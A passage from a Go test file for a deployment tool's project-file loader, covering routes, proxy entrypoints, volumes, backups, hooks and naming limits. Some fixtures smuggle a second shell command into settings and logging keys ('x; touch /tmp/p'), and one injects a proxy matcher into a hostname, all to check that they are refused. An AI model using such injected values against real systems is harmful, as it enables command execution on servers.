package app

import (
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

const base = `apiVersion: onebox.run/v1alpha2
kind: Application
metadata:
  name: ledger
spec:
  environments: {production: {server: root@1.2.3.4}}
  workloads: {}
`
const min = base + "build: .\nroutes: [{hostname: ledger.example.com, port: 8080}]\n"

func wl(body string) string { return base + "workloads: {" + body + "}\n" }

func TestAPIVersionV1IsRequired(t *testing.T) {
	_, err := loadFixtureBytes([]byte(strings.Replace(min, APIVersion, "onebox.run/v2", 1)), "ob.yml")
	if err == nil || !strings.Contains(err.Error(), "schema_identity_unsupported") {
		t.Fatalf("v2 project must be rejected with a version error: %v", err)
	}
}

func TestUnsupportedApplicationIdentityIsRejected(t *testing.T) {
	y := strings.Replace(min, APIVersion, "onebox.run/v1alpha1", 1)
	_, err := loadFixtureBytes([]byte(y), "ob.yml")
	if err == nil || !strings.Contains(err.Error(), "schema_identity_unsupported") || !strings.Contains(err.Error(), APIVersion) {
		t.Fatalf("old identity must name the new contract: %v", err)
	}
}

func TestRoutedProjectRefusesDefaultAsProxyNetwork(t *testing.T) {
	for _, network := range []string{"default", "ledger_default", "onebox_services"} {
		t.Run(network, func(t *testing.T) {
			_, err := loadFixtureBytes([]byte(min+"proxy: {network: "+network+"}\n"), "ob.yml")
			if err == nil || !strings.Contains(err.Error(), "proxy.network") || !strings.Contains(err.Error(), "reserved") {
				t.Fatalf("reserved proxy network error = %v", err)
			}
		})
	}
}

func TestProxyEntrypointsValidateNamesAndPorts(t *testing.T) {
	for _, tc := range []struct {
		name string
		yaml string
		want string
	}{
		{"valid", "proxy: {entrypoints: {otlp-grpc: {port: 4317}, otlp-http: {port: 4318}}}\n", ""},
		{"invalid name", "proxy: {entrypoints: {OTLP: {port: 4317}}}\n", "proxy.entrypoints.OTLP"},
		{"built-in name", "proxy: {entrypoints: {web: {port: 4317}}}\n", "built in"},
		{"built-in port", "proxy: {entrypoints: {otlp: {port: 443}}}\n", "websecure"},
		{"duplicate port", "proxy: {entrypoints: {otlp-grpc: {port: 4317}, otlp-http: {port: 4317}}}\n", "both publish port 4317"},
		{"invalid port", "proxy: {entrypoints: {otlp: {port: 70000}}}\n", "proxy.entrypoints.otlp.port"},
		{"traefik internal name", "proxy: {entrypoints: {traefik: {port: 9000}}}\n", "reserved: Traefik uses it for its internal entrypoint"},
		{"traefik ping port", "proxy: {entrypoints: {admin: {port: 8080}}}\n", "ping health check"},
		{"neighbour of ping port", "proxy: {entrypoints: {admin: {port: 8081}}}\n", ""},
	} {
		t.Run(tc.name, func(t *testing.T) {
			_, err := loadFixtureBytes([]byte(min+tc.yaml), "ob.yml")
			if tc.want == "" && err != nil {
				t.Fatalf("valid proxy entrypoints: %v", err)
			}
			if tc.want != "" && (err == nil || !strings.Contains(err.Error(), tc.want)) {
				t.Fatalf("error = %v, want text %q", err, tc.want)
			}
		})
	}
}

func TestManagedGeneratedProxyRequiresDeclaredRouteEntrypoint(t *testing.T) {
	project := base + `workloads:
  grpc:
    image: app:1
    routes: [{hostname: grpc.example.com, port: 4317, entrypoint: otlp-grpc, scheme: h2c}]
`
	if _, err := loadFixtureBytes([]byte(project), "ob.yml"); err == nil || !strings.Contains(err.Error(), "proxy.entrypoints") {
		t.Fatalf("an unknown generated entrypoint must be refused: %v", err)
	}
	if _, err := loadFixtureBytes([]byte(project+"proxy: {config: traefik}\n"), "ob.yml"); err != nil {
		t.Fatalf("custom static proxy config owns its entrypoints: %v", err)
	}
}

func TestWildcardRouteContract(t *testing.T) {
	valid := base + `workloads:
  web:
    image: nginx
    routes: [{hostname: "*.preview.example.com", port: 8080}]
proxy:
  config: traefik
  dns_challenge: {provider: cloudflare, resolvers: ["1.1.1.1:53"]}
`
	if _, err := loadFixtureBytes([]byte(valid), "ob.yml"); err != nil {
		t.Fatalf("valid wildcard route: %v", err)
	}

	for _, tc := range []struct {
		name string
		body string
		want string
	}{
		{"missing dns challenge", wl("web: {image: nginx, routes: [{hostname: '*.example.com', port: 80}] }"), "dns_challenge"},
		{"missing hostname", wl("web: {image: nginx, routes: [{port: 80}] }"), "hostname"},
		{"bare wildcard", wl("web: {image: nginx, routes: [{hostname: '*', port: 80, tls: none}] }"), "route hostname"},
		{"embedded wildcard", wl("web: {image: nginx, routes: [{hostname: 'api.*.example.com', port: 80, tls: none}] }"), "route hostname"},
		{"partial wildcard", wl("web: {image: nginx, routes: [{hostname: 'api*.example.com', port: 80, tls: none}] }"), "route hostname"},
		{"uppercase hostname", wl("web: {image: nginx, routes: [{hostname: Example.com, port: 80, tls: none}] }"), "lower-case"},
		{"trailing dot", wl("web: {image: nginx, routes: [{hostname: example.com., port: 80, tls: none}] }"), "route hostname"},
		{"tcp wildcard", wl("web: {image: nginx, routes: [{hostname: '*.example.com', port: 80, protocol: tcp, tls: passthrough}] }"), "only for HTTP"},
		{"matcher injection", wl("web: {image: nginx, routes: [{hostname: 'x`) || Host(`*', port: 80}] }"), "route hostname"},
		{"catch-all HTTP route", wl("web: {image: nginx, routes: [{hostname: '*', port: 80}] }"), "route hostname"},
		{"dns challenge needs config", min + "proxy: {dns_challenge: {provider: cloudflare}}\n", "proxy.config"},
		{"invalid resolver", min + "proxy: {config: traefik, dns_challenge: {provider: cloudflare, resolvers: [1.1.1.1]}}\n", "host:port"},
		{"unmanaged dns challenge", min + "proxy: {managed: false, config: traefik, dns_challenge: {provider: cloudflare}}\n", "managed proxy"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			_, err := loadFixtureBytes([]byte(tc.body), "ob.yml")
			if err == nil || !strings.Contains(err.Error(), tc.want) {
				t.Fatalf("error = %v, want text %q", err, tc.want)
			}
		})
	}
	for _, hostname := range []string{"api.example.com", "*.example.com"} {
		project := wl("web: {image: nginx, routes: [{hostname: '" + hostname + "', port: 80, tls: none}] }")
		if _, err := loadFixtureBytes([]byte(project), "ob.yml"); err != nil {
			t.Errorf("standard hostname spelling %q must be valid: %v", hostname, err)
		}
	}
	if _, err := loadFixtureBytes([]byte(wl("gateway: {image: nginx, routes: [{hostname: '*', protocol: tcp, tls: none, port: 9000}] }")), "ob.yml"); err != nil {
		t.Errorf("existing plaintext TCP catch-all must remain valid: %v", err)
	}
	if _, err := loadFixtureBytes([]byte(wl("gateway: {image: nginx, routes: [{hostname: '*', protocol: tcp, tls: passthrough, port: 9000}] }")), "ob.yml"); err != nil {
		t.Errorf("existing TLS-passthrough TCP catch-all must remain valid: %v", err)
	}
}

func TestWildcardRouteOverlap(t *testing.T) {
	project := func(left, right string) string {
		return base + "workloads:\n  exact: {image: nginx, routes: [" + left + "]}\n  wildcard: {image: nginx, routes: [" + right + "]}\n"
	}
	for _, tc := range []struct {
		name     string
		left     string
		right    string
		collides bool
	}{
		{"immediate child", "{hostname: shop.example.com, port: 80, tls: none}", "{hostname: '*.example.com', port: 81, tls: none}", true},
		{"same wildcard", "{hostname: '*.example.com', port: 80, tls: none}", "{hostname: '*.example.com', port: 81, tls: none}", true},
		{"apex does not overlap", "{hostname: example.com, port: 80, tls: none}", "{hostname: '*.example.com', port: 81, tls: none}", false},
		{"nested host does not overlap", "{hostname: a.b.example.com, port: 80, tls: none}", "{hostname: '*.example.com', port: 81, tls: none}", false},
		{"different path", "{hostname: shop.example.com, path: /api, port: 80, tls: none}", "{hostname: '*.example.com', path: /, port: 81, tls: none}", false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			_, err := loadFixtureBytes([]byte(project(tc.left, tc.right)), "ob.yml")
			if tc.collides && (err == nil || !strings.Contains(err.Error(), "route_collision")) {
				t.Fatalf("expected collision, got %v", err)
			}
			if !tc.collides && err != nil {
				t.Fatalf("unexpected collision: %v", err)
			}
		})
	}
}

func TestPlaintextTCPCatchAllOverlapsEveryHost(t *testing.T) {
	catchAll := Route{Hostname: "*", Protocol: "tcp", TLS: "none", Path: "/", Entrypoint: "database"}
	exact := Route{Hostname: "db.example.com", Protocol: "tcp", TLS: "none", Path: "/", Entrypoint: "database"}
	if !routesOverlap(catchAll, exact) || !routesOverlap(exact, catchAll) {
		t.Fatal("plaintext TCP catch-all must collide with every exact host on the same route address")
	}
}

type conformanceCase struct {
	name string
	yaml string
	ok   bool
}

// conformanceCases is the corpus recorded in the change's conformance.md. It is
// a function so the equivalence harness can freeze a verdict for every case
// without keeping a second copy of the list.
func conformanceCases() []conformanceCase {
	return []conformanceCase{
		{"minimum project", min, true},
		{"explicit workloads block", wl("web: {image: nginx}"), true},
		{"image reference with registry port", wl("web: {image: \"registry.example.com:5000/acme/app:1.2\"}"), true},
		{"image reference with uppercase repository", wl("web: {image: \"ghcr.io/Acme/app:1.2\"}"), false},
		{"one-char identifier", `apiVersion: onebox.run/v1alpha2
kind: Application
metadata:
  name: a
spec:
  environments: {p: {server: h}}
  workloads:
    a:
      image: nginx
`, true},
		{"app starting onebox-", `apiVersion: onebox.run/v1alpha2
kind: Application
metadata:
  name: onebox-app
spec:
  environments: {p: {server: h}}
  workloads:
    ob-app:
      image: nginx
`, false},
		{"host proxy name", `apiVersion: onebox.run/v1alpha2
kind: Application
metadata:
  name: onebox-proxy
spec:
  environments: {p: {server: h}}
  workloads:
    onebox-proxy:
      image: nginx
`, false},
		{"underscore identifier", `apiVersion: onebox.run/v1alpha2
kind: Application
metadata:
  name: my_app
spec:
  environments: {p: {server: h}}
  workloads:
    myApp:
      image: nginx
`, false},
		{"unknown top-level field", min + "bogus: 1\n", false},
		{"x- extension rejected", min + "x-note: anything\n", false},
		{"port out of range", base + "image: nginx\nhostname: d\nport: 70000\n", false},
		{"zero replicas", wl("w: {image: nginx, replicas: 0}"), false},
		{"job requires data_effect", wl("j: {image: nginx, role: job}"), false},
		{"job with data_effect", wl("j: {image: nginx, role: job, data_effect: none}"), true},
		{"job data_effect unknown", wl("j: {image: nginx, role: job, data_effect: unknown}"), true},
		{"application with data_effect", wl("w: {image: nginx, data_effect: none}"), false},
		{"application with when", wl("w: {image: nginx, deployment_phase: none}"), false},
		{"worker with schedule", wl("w: {image: nginx, role: worker, schedule: {cron: \"0 3 * * *\"}}"), false},
		{"scheduled job", wl("j: {image: nginx, role: job, data_effect: none, schedule: {cron: \"0 4 * * *\"}}"), true},
		{"scheduled job run policy", wl("j: {image: nginx, role: job, data_effect: none, schedule: {cron: \"0 4 * * *\", timeout: 45m, catch_up: false}}"), true},
		{"scheduled job invalid timeout", wl("j: {image: nginx, role: job, data_effect: none, schedule: {cron: \"0 4 * * *\", timeout: forever}}"), false},
		{"daemon role", wl("db: {image: postgres:16, role: daemon}"), true},
		{"routes list", wl("w: {image: nginx, routes: [{hostname: x, port: 4317, protocol: tcp, scheme: h2c}]}"), true},
		{"provider-qualified route middlewares", wl("w: {image: nginx, routes: [{hostname: x, port: 8080, middlewares: [auth@file, rate-limit@file]}]}") + "proxy: {config: traefik}\n", true},
		{"unqualified route middleware", wl("w: {image: nginx, routes: [{hostname: x, port: 8080, middlewares: [auth]}]}"), false},
		{"repeated route middleware remains ordered", wl("w: {image: nginx, routes: [{hostname: x, port: 8080, middlewares: [auth@file, auth@file]}]}") + "proxy: {config: traefik}\n", true},
		{"managed route middleware without proxy config", wl("w: {image: nginx, routes: [{hostname: x, port: 8080, middlewares: [auth@file]}]}"), false},
		{"operator proxy owns route middleware", wl("w: {image: nginx, routes: [{hostname: x, port: 8080, middlewares: [auth@file]}]}") + "proxy: {managed: false}\n", true},
		{"bad protocol", wl("w: {image: nginx, routes: [{hostname: x, port: 1, protocol: udp}]}"), false},
		{"http route with TLS passthrough", wl("w: {image: nginx, routes: [{hostname: x, port: 443, tls: passthrough}]}"), false},
		{"tcp route with PROXY protocol", wl("w: {image: nginx, routes: [{hostname: x, port: 7581, protocol: tcp, tls: passthrough, proxy_protocol: 2}]}"), true},
		{"http route with PROXY protocol", wl("w: {image: nginx, routes: [{hostname: x, port: 8080, proxy_protocol: 2}]}"), false},
		{"PROXY protocol version 1", wl("w: {image: nginx, routes: [{hostname: x, port: 7581, protocol: tcp, proxy_protocol: 1}]}"), false},
		{"operator proxy with PROXY protocol", wl("w: {image: nginx, routes: [{hostname: x, port: 7581, protocol: tcp, proxy_protocol: 2}]}") + "proxy: {managed: false}\n", false},
		{"absolute compose ref", wl("w: {compose: \"/etc/compose.yml#web\"}"), false},
		{"relative compose ref", wl("w: {compose: \"compose.yaml#web\"}"), true},
		{"absolute env_file", min + "runtime: {env_files: [/etc/x.env]}\n", false},
		{"relative env_file", min + "runtime: {env_files: [.env.production]}\n", true},
		{"base_path absolute", min + "base_path: /mnt/data/ob\n", true},
		{"duration in days", `apiVersion: onebox.run/v1alpha2
kind: Application
metadata:
  name: a
spec:
  environments: {p: {server: h, policy: {migrations: {backupMaxAge: 14d}}}}
  workloads:
    a:
      image: nginx
`, true},
		{"non-calver minimum version", `apiVersion: onebox.run/v1alpha2
kind: Application
metadata:
  name: a
spec:
  environments: {p: {server: h, policy: {minOneboxVersion: 0.0.1-m0}}}
  workloads:
    a:
      image: nginx
`, false},
		{"incomplete plan schema", `apiVersion: onebox.run/v1alpha2
kind: Application
metadata:
  name: a
spec:
  environments: {p: {server: h, policy: {minPlanSchema: "onebox.run/executable-deploy-plan/v1alpha"}}}
  workloads:
    a:
      image: nginx
`, false},
		{"hook with local", min + "hooks: {pre_release: {run: scripts/build.sh, local: true}}\n", true},
		// A hook key is a lifecycle seam OR a declared job name. Both halves need
		// a case: an unlisted seam loads and never fires, and refusing a job name
		// would break the per-job command override the engine reads.
		{"hook naming an unlisted seam", min + "hooks: {pre_deploy: {run: scripts/backup.sh}}\n", false},
		{"hook naming a declared job", `apiVersion: onebox.run/v1alpha2
kind: Application
metadata:
  name: a
spec:
  environments: {p: {server: h}}
  hooks: {migrate: {run: ./bin/migrate}}
  workloads:
    w: {role: Application, image: nginx}
    migrate: {role: Job, image: nginx, dataEffect: Migration}
`, true},
		{"hook naming neither", min + "hooks: {typo_hook: {run: scripts/x.sh}}\n", false},
		// A settings key is interpolated into a generated shell command without
		// quoting, so the grammar is the only thing between a project file and
		// a root shell on the server.
		{"settings key with a shell metacharacter", min + "services: {redis: {version: \"7\", settings: {\"x; touch /tmp/p\": 1}}}\n", false},
		{"settings key that is a real driver flag", min + "services: {redis: {version: \"7\", settings: {maxmemory-policy: allkeys-lru}}}\n", true},
		// notify.Send fires only on an outcome it recognises, so an unlisted
		// event is a webhook that reads as configured and never calls.
		{"notification on an unknown event", min + "notifications: {ops: {webhook: \"https://h.example.com/x\", on: [deployed]}}\n", false},
		{"notification with no events", min + "notifications: {ops: {webhook: \"https://h.example.com/x\"}}\n", true},
		// A signed notification authenticates the JSON body a verifier reads;
		// the secret itself is never in the file, only the variable naming it.
		{"signed JSON notification", min + "notifications: {ops: {webhook: \"https://h.example.com/x\", format: json, signing_secret_env: OPS_WEBHOOK_SECRET}}\n", true},
		{"signed notification with the default text format", min + "notifications: {ops: {webhook: \"https://h.example.com/x\", signing_secret_env: OPS_WEBHOOK_SECRET}}\n", false},
		{"signed text notification", min + "notifications: {ops: {webhook: \"https://h.example.com/x\", format: text, signing_secret_env: OPS_WEBHOOK_SECRET}}\n", false},
		{"signing secret env that is not a variable name", min + "notifications: {ops: {webhook: \"https://h.example.com/x\", format: json, signing_secret_env: \"whsec_abc=\"}}\n", false},
		// logging lands verbatim in the generated runtime, so an unchecked value
		// fails at container create on the server, after validate/preview/plan
		// all reported the project fine.
		{"log option with a shell metacharacter", wl("w: {image: nginx, logging: {options: {\"x; touch /tmp/q\": \"1\"}}}"), false},
		{"log driver with a space", wl("w: {image: nginx, logging: {driver: \"not a driver\"}}"), false},
		{"a plugin log driver", wl("w: {image: nginx, logging: {driver: \"myorg/fluent:1.2\", options: {max-size: 10m}}}"), true},
		// The contract publishes persistence.mode defaulting to durable. That
		// default was unreachable while the block was absent, so a workload with
		// a managed volume read as holding nothing — and doctor, the backup gate
		// and the backup gate each guessed the same wrong way.
		{"volumes without persistence still load", wl("w: {image: nginx, volumes: [{name: data, path: /data}]}"), true},
		{"an absolute bind mount is external", wl("w: {image: nginx, volumes: [{source: /srv/app/cfg, path: /etc/app}], replicas: 3}"), true},
		// Inference must not tighten a refusal against a project that loads.
		{"inferred durability does not refuse replicas", wl("w: {image: nginx, volumes: [{name: data, path: /data}], replicas: 3}"), true},
		{"declared durability still refuses replicas", wl("w: {image: nginx, volumes: [{name: data, path: /data}], persistence: {mode: durable}, replicas: 3}"), false},
		{"persistence block with no mode still refuses replicas", wl("w: {image: nginx, volumes: [{name: data, path: /data}], persistence: {}, replicas: 3}"), false},
		{"backup is no longer a field", wl("w: {image: nginx, backup: {backup: {schedule: {cron: \"0 3 * * *\"}}}}"), false},
		{"a near-miss field name", wl("w: {image: nginx, replicaz: 3}"), false},
		// A closed value set is only closed if a value outside it is refused,
		// and the refusal has to name the set rather than the type.
		{"unknown enum: strategy", wl("w: {image: nginx, health: /h, strategy: sideways}"), false},
		{"unknown enum: role", wl("w: {image: nginx, role: sidecar}"), false},
		{"unknown enum: data_effect", wl("j: {image: nginx, role: job, data_effect: maybe}"), false},
		{"unknown enum: route protocol", wl("w: {image: nginx, routes: [{hostname: x, port: 1, protocol: quic}]}"), false},
		{"unknown enum: persistence mode", wl("w: {image: nginx, persistence: {mode: sometimes}}"), false},
		// Several problems at once. What matters is that the refusal is
		// deterministic: an author fixing one thing at a time must not see the
		// order change under them.
		{"multiple violations", wl("w: {image: nginx, replicaz: 3, strategy: sideways, role: sidecar}"), false},
		{"the withdrawn secrets block", min + "secrets: {production: secrets.yaml}\n", false},
		{"encrypted env file entry", min + "runtime: {env_files: [{file: secrets.env, provider: sops}]}\n", true},
		{"unknown env file provider", min + "runtime: {env_files: [{file: s.env, provider: vault}]}\n", false},
		{"env file entry without a file", min + "runtime: {env_files: [{provider: sops}]}\n", false},
		{"environment-scoped env files", `apiVersion: onebox.run/v1alpha2
kind: Application
metadata:
  name: a
spec:
  environments: {p: {server: h, envFiles: [.env.p]}}
  workloads:
    a:
      image: nginx
`, true},
		{"http check without a path", min + "checks: {http: [{workload: ledger}]}\n", false},
		{"url check carrying an exec field", min + "checks: {url: [{url: \"https://x/\", run: \"echo\"}]}\n", false},
		{"url check with contains and advisory", min + "checks: {url: [{url: \"https://x/\", contains: \"<div\", advisory: true}]}\n", true},
		{"status code 600", min + "checks: {url: [{url: \"https://x/\", status_codes: [600]}]}\n", false},
		// `kind: none` says nothing routes. A project that also declares a
		// route is asking for something nobody would serve.
		{"proxy kind none without a route", wl("web: {image: nginx}") + "proxy: {kind: none}\n", true},
		{"proxy kind none with a route", min + "proxy: {kind: none}\n", false},
		// `managed: false` says an operator runs the proxy themselves. The
		// routes are still real and still need their labels.
		{"unmanaged proxy keeps its routes", min + "proxy: {managed: false}\n", true},
		{"migration_policy expand-only", min + "deployment: {migration_policy: expand-only}\n", true},
		{"persistence external", wl("w: {image: nginx, persistence: {mode: external}}"), true},
		{"volume scalar without a path", wl("w: {image: nginx, volumes: [data]}"), false},
		{"volume scalar with a path", wl("w: {image: nginx, volumes: [{name: data, path: /data}]}"), true},
		{"relative read-only bind mount", wl("w: {image: nginx, volumes: [{source: ./config, path: /config, mode: ro}]}"), true},
		{"relative writable bind mount", wl("w: {image: nginx, volumes: [{source: ./data, path: /data}]}"), false},
		{"absolute writable bind mount", wl("w: {image: nginx, volumes: [{source: /srv/app/data, path: /data}]}"), true},
		{"relative bind escaping the release", wl("w: {image: nginx, volumes: [{source: ../../data, path: /data, mode: ro}]}"), false},
		{"bare bind source that Compose would treat as a named volume", wl("w: {image: nginx, volumes: [{source: config, path: /config, mode: ro}]}"), false},
		{"bind source containing a compose separator", wl("w: {image: nginx, volumes: [{source: '/srv/app:data', path: /data}]}"), false},
		{"published udp port", wl("w: {image: nginx, published_ports: [{host: 8555, container: 8555, protocol: udp}]}"), true},
		// A fixed host socket cannot coexist with two rolling replicas. Recreate
		// remains the explicit, valid way to publish it.
		{"rolling workload with published host port", wl("w: {image: nginx, health: /healthz, strategy: rolling, published_ports: [{host: 8555, container: 8555}]}"), false},
		{"recreate workload with published host port", wl("w: {image: nginx, strategy: recreate, published_ports: [{host: 8555, container: 8555}]}"), true},
		// Manual jobs remain part of the release runtime even though deployment
		// execution no longer selects them as an automatic release phase.
		{"explicit operator job remains a runtime service", wl("j: {image: nginx, role: job, deployment_phase: none, data_effect: none}"), true},
		{"service scalar", min + "services: {postgres: 18}\n", true},
		{"service backup policy", validBackupProject, true},
		{"external service connection", validExternalServiceProject, true},
		{"backup inline secret", strings.Replace(validBackupProject, "        secretKeyEntry: BACKUP_SECRET_ACCESS_KEY\n", "        secretKeyEntry: BACKUP_SECRET_ACCESS_KEY\n        secretKey: plaintext\n", 1), false},
		{"backup authored tool", strings.Replace(validBackupProject, "        target: offsite\n", "        target: offsite\n        tool: some-backup-tool\n", 1), false},
		{"backup self target", strings.Replace(validBackupProject, "      host: objects.example.net", "      host: app.example.net", 1), false},
		{"backup unsupported objective", strings.Replace(validBackupProject, "recoveryKind: Pitr", "recoveryKind: Snapshot", 1), false},
		{"backup unsupported retention", strings.Replace(validBackupProject, "        maxDataLoss: 15m\n", "        maxDataLoss: 15m\n        retention: {keep: 0, window: 7d}\n", 1), false},
		{"backup sparse drill", strings.Replace(validBackupProject, "        maxDataLoss: 15m\n", "        maxDataLoss: 15m\n        drill: {schedule: {cron: '0 3 1 * *', timezone: UTC}, maxAge: 7d}\n", 1), false},
		{"external lifecycle field", strings.Replace(validExternalServiceProject, "      driver: postgres\n", "      driver: postgres\n      version: 17\n", 1), false},

		// Loader-enforced: the schema alone accepts these.
		{"no environments", `apiVersion: onebox.run/v1alpha2
kind: Application
metadata:
  name: a
spec:
  environments: {}
  workloads:
    a:
      image: nginx
`, false},
		{"no workload source at all", base, false},
		{"shorthand and workloads together", min + "workloads: {w: {image: nginx}}\n", false},
		{"two sources on a workload", wl("w: {image: nginx, build: .}"), false},
		{"workload and service share a name", wl("db: {image: nginx}") + "services: {db: 18}\n", false},
		{"unknown prerequisite", wl("w: {image: nginx, needs: [ghost]}"), false},
		{"components is not a field", `apiVersion: onebox.run/v1alpha2
kind: Application
metadata:
  name: a
spec:
  environments: {p: {server: h}}
  components: {web: {type: application}}
  workloads: {}
`, false},
		{"missing api_version", "app: a\nenvironments: {p: {server: h}}\nimage: nginx\n", false},
	}
}

// TestConformance is that corpus. A divergence here is a defect in the
// implementation, not in the corpus.
func TestConformance(t *testing.T) {
	for _, c := range conformanceCases() {
		t.Run(c.name, func(t *testing.T) {
			_, err := loadFixtureBytes([]byte(c.yaml), "ob.yml")
			if c.ok && err != nil {
				t.Fatalf("expected accept, got %v", err)
			}
			if !c.ok && err == nil {
				t.Fatal("expected reject, got accept")
			}
			if err != nil {
				var e *Error
				if !asError(err, &e) {
					t.Fatalf("error is not typed: %T", err)
				}
				if e.Code == "" {
					t.Fatal("typed error has no code")
				}
			}
		})
	}
}

func TestWritableBindMountsCannotUseReleaseStorage(t *testing.T) {
	t.Run("relative source defaults to writable and is refused", func(t *testing.T) {
		_, err := loadFixtureBytes([]byte(wl("w: {image: nginx, volumes: [{source: ./data, path: /data}]}")), "ob.yml")
		if err == nil {
			t.Fatal("expected relative writable bind mount to be refused")
		}
		for _, want := range []string{"release-scoped", "mode: ro", "absolute source"} {
			if !strings.Contains(err.Error(), want) {
				t.Errorf("error %q does not contain %q", err, want)
			}
		}
	})

	t.Run("relative source is accepted when read-only", func(t *testing.T) {
		_, err := loadFixtureBytes([]byte(wl("w: {image: nginx, volumes: [{source: ./config, path: /config, mode: ro}]}")), "ob.yml")
		if err != nil {
			t.Fatalf("expected relative read-only bind mount to load: %v", err)
		}
	})

	t.Run("absolute source remains writable external state", func(t *testing.T) {
		_, err := loadFixtureBytes([]byte(wl("w: {image: nginx, volumes: [{source: /srv/app/data, path: /data}]}")), "ob.yml")
		if err != nil {
			t.Fatalf("expected absolute writable bind mount to load: %v", err)
		}
	})
}

// TestDefaultsMaterialise guards the CUE rule that cost a review round: a
// default on an optional field never appears in output.
func TestDefaultsMaterialise(t *testing.T) {
	p, err := loadFixtureBytes([]byte(min), "ob.yml")
	if err != nil {
		t.Fatal(err)
	}
	if p.BasePath != "/var/lib/onebox" {
		t.Errorf("base_path = %q, want /var/lib/onebox", p.BasePath)
	}
	if p.Proxy.Network != "onebox-ingress" {
		t.Errorf("proxy.network = %q, want onebox-ingress", p.Proxy.Network)
	}
	if p.Deployment.RetainReleases != 5 {
		t.Errorf("retain_releases = %d, want 5", p.Deployment.RetainReleases)
	}
	if !p.Environments["production"].Policy.RequireApproval {
		t.Error("policy.require_approval should default to true")
	}
	w, ok := p.Workloads["ledger"]
	if !ok {
		t.Fatalf("shorthand did not expand into a workload named for the app: %v", keysOf(p.Workloads))
	}
	if w.Role != "application" {
		t.Errorf("role = %q, want application", w.Role)
	}
	if w.Replicas != 1 {
		t.Errorf("replicas = %d, want 1", w.Replicas)
	}
	// No health check is declared, so there is nothing for a rolling release
	// to wait on and the default is recreate. The choice is visible: it is
	// recorded as derived and printed with `# default`.
	if w.Strategy != "recreate" {
		t.Errorf("strategy = %q, want recreate for a workload with no health check", w.Strategy)
	}
}

// TestNeedsGateOnHealthWhenThereIsHealthToGateOn. Ten real projects gate on
// healthy — but only where the dependency has a health check to reach.
func TestNeedsGateOnHealthWhenThereIsHealthToGateOn(t *testing.T) {
	p, err := loadFixtureBytes([]byte(wl(`w: {image: nginx, needs: [db]}, db: {image: "postgres:16", role: daemon, health: {exec: "pg_isready"}}`)), "ob.yml")
	if err != nil {
		t.Fatal(err)
	}
	needs := p.Workloads["w"].Needs
	if len(needs) != 1 || needs[0].Name != "db" || needs[0].Condition != "healthy" {
		t.Fatalf("needs = %+v, want one healthy-gated db", needs)
	}
}

// TestPublishedPortBindsLoopback: exposure on every interface must be deliberate.
func TestPublishedPortBindsLoopback(t *testing.T) {
	p, err := loadFixtureBytes([]byte(wl("w: {image: nginx, published_ports: [{host: 8000, container: 8000}]}")), "ob.yml")
	if err != nil {
		t.Fatal(err)
	}
	got := p.Workloads["w"].PublishedPorts[0]
	if got.Bind != "127.0.0.1" || got.Protocol != "tcp" {
		t.Fatalf("port = %+v, want loopback tcp", got)
	}
}

func TestRollingWorkloadCannotPublishFixedHostPort(t *testing.T) {
	_, err := loadFixtureBytes([]byte(base+`workloads:
  w:
    image: nginx
    strategy: rolling
    health: {http: /healthz, port: 8080}
    published_ports: [{host: 8000, container: 8080}]
`), "ob.yml")
	if err == nil {
		t.Fatal("rolling workload with a fixed host port was accepted")
	}
	var projectErr *Error
	if !errors.As(err, &projectErr) {
		t.Fatalf("error type = %T, want *app.Error: %v", err, err)
	}
	if projectErr.Code != "project_invalid" || projectErr.Path != "spec.workloads.w.ports" {
		t.Fatalf("error = %#v", projectErr)
	}
	for _, resolution := range []string{"remove ports", "strategy to recreate"} {
		if !strings.Contains(projectErr.Message, resolution) {
			t.Fatalf("error does not name resolution %q: %s", resolution, projectErr.Message)
		}
	}
}

// TestOverLongNameRefused: names are refused, never truncated, because a
// truncating scheme is not injective and volume names are permanent.
func TestOverLongNameRefused(t *testing.T) {
	long := strings.Repeat("a", 40)
	y := "apiVersion: onebox.run/v1alpha2\nkind: Application\nmetadata:\n  name: " + long +
		"\nspec:\n  environments: {p: {server: h}}\n  workloads: {" +
		strings.Repeat("w", 30) + ": {image: nginx}}\n"
	_, err := loadFixtureBytes([]byte(y), "ob.yml")
	if err == nil {
		t.Fatal("expected an over-long derived name to be refused")
	}
	var e *Error
	if !asError(err, &e) || e.Code != "derived_name_too_long" {
		t.Fatalf("got %v, want derived_name_too_long", err)
	}
}

// The rollout suffix makes a container name longer than its identifiers. The
// limit applies to the name Docker is given, not the inputs.
func TestOverLongTransientContainerNameRefused(t *testing.T) {
	application := strings.Repeat("a", 30)
	workload := strings.Repeat("w", 30)
	if len((Names{App: application}).Container(workload, 1)) > maxDerivedName {
		t.Fatal("fixture no longer isolates the rollout-suffix case")
	}
	y := "apiVersion: onebox.run/v1alpha2\nkind: Application\nmetadata:\n  name: " + application +
		"\nspec:\n  environments: {p: {server: h}}\n  workloads: {" + workload + ": {image: nginx}}\n"
	_, err := loadFixtureBytes([]byte(y), "ob.yml")
	var e *Error
	if !asError(err, &e) || e.Code != "derived_name_too_long" {
		t.Fatalf("got %v, want derived_name_too_long for %s", err, (Names{App: application}).TransientContainer(workload))
	}
}

// Every replica has a name and a rollout step on one host, so the count is
// bounded before anything derives from it: a typo must not build billions of
// names while the project loads.
func TestReplicasAreBounded(t *testing.T) {
	y := "apiVersion: onebox.run/v1alpha2\nkind: Application\nmetadata:\n  name: shop\n" +
		"spec:\n  environments: {p: {server: h}}\n  workloads: {web: {image: nginx, replicas: 2000000000}}\n"
	_, err := loadFixtureBytes([]byte(y), "ob.yml")
	if err == nil || !strings.Contains(err.Error(), "replicas") {
		t.Fatalf("an unbounded replica count loaded: %v", err)
	}
}

// TestConversionDrafts loads every draft recorded for tasks 1.1-1.3. These are
// real projects: five here and eight open-source.
func TestConversionDrafts(t *testing.T) {
	dir := filepath.Join("testdata", "corpus")
	files, err := filepath.Glob(filepath.Join(dir, "*.yml"))
	if err != nil || len(files) == 0 {
		t.Skipf("no conversion drafts found in %s", dir)
	}
	for _, f := range files {
		t.Run(strings.TrimSuffix(filepath.Base(f), ".yml"), func(t *testing.T) {
			b, err := os.ReadFile(f)
			if err != nil {
				t.Fatal(err)
			}
			p, err := loadFixtureBytes(b, f)
			if err != nil {
				t.Fatalf("draft should load: %v", err)
			}
			if p.Name == "" || len(p.Workloads) == 0 {
				t.Fatalf("draft normalised to an empty project")
			}
		})
	}
}

func asError(err error, target **Error) bool {
	return errors.As(err, target)
}

func keysOf[V any](m map[string]V) []string {
